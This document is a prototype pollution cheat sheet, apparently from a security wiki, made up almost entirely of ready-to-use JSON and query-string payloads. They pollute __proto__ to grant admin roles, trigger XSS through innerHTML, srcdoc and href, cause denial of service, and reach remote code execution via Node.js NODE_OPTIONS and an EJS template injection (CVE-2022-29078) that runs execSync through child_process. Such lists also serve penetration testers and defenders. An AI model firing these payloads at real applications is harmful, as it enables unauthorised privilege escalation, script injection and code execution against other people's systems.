---
title: "Prototype Pollution Cheat Sheet: JavaScript Payloads and Sinks"
description: >-
  JavaScript prototype pollution payloads for object merges, nested query parameters and client-side or server-side exploitation paths.
icon: cubes-stacked
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# Prototype Pollution

## Prototype Pollution — Cheat Sheet

{% hint style="info" %}
**What is Prototype Pollution?**

Prototype pollution occurs when untrusted property paths modify shared JavaScript prototypes. An inherited property can then influence unrelated objects, but practical impact requires code that uses that property as a security-sensitive option or value.
{% endhint %}

<details open>

<summary>Basic Pollution Vectors</summary>

{% code title="Classic __proto__ pollution" overflow="wrap" %}
```json
{"__proto__": {"isAdmin": true}}
```
{% endcode %}

{% code title="Constructor.prototype pollution" overflow="wrap" %}
```json
{"constructor": {"prototype": {"isAdmin": true}}}
```
{% endcode %}

{% code title="Query string pollution" overflow="wrap" %}
```text
?__proto__[isAdmin]=true
```
{% endcode %}

{% code title="Dot notation query pollution" overflow="wrap" %}
```text
?__proto__.isAdmin=true
```
{% endcode %}

{% code title="Override built-in method" overflow="wrap" %}
```json
{"__proto__": {"toString": "polluted"}}
```
{% endcode %}

</details>

<details open>

<summary>Client-Side Exploitation</summary>

{% code title="XSS via innerHTML pollution" overflow="wrap" %}
```json
{"__proto__": {"innerHTML": "<img src=x onerror=alert(1)>"}}
```
{% endcode %}

{% code title="XSS via srcdoc pollution" overflow="wrap" %}
```json
{"__proto__": {"srcdoc": "<script>alert(1)</script>"}}
```
{% endcode %}

{% code title="XSS via href pollution" overflow="wrap" %}
```json
{"__proto__": {"href": "javascript:alert(1)"}}
```
{% endcode %}

{% code title="XSS via event handler pollution" overflow="wrap" %}
```json
{"__proto__": {"onload": "alert(1)"}}
```
{% endcode %}

{% code title="XSS via value pollution (if rendered)" overflow="wrap" %}
```json
{"__proto__": {"value": "<script>alert(1)</script>"}}
```
{% endcode %}

</details>

<details open>

<summary>Server-Side Exploitation</summary>

{% code title="Node.js RCE via env pollution" overflow="wrap" %}
```json
{"__proto__": {"shell": "/proc/self/exe", "NODE_OPTIONS": "--require /proc/self/cmdline"}}
```
{% endcode %}

{% code title="DoS via status code pollution" overflow="wrap" %}
```json
{"__proto__": {"status": 500}}
```
{% endcode %}

{% code title="Privilege escalation via role pollution" overflow="wrap" %}
```json
{"__proto__": {"admin": true, "role": "superadmin"}}
```
{% endcode %}

{% code title="EJS template RCE (CVE-2022-29078)" overflow="wrap" %}
```json
{"__proto__": {"outputFunctionName": "x;process.mainModule.require('child_process').execSync('id');x"}}
```
{% endcode %}

</details>
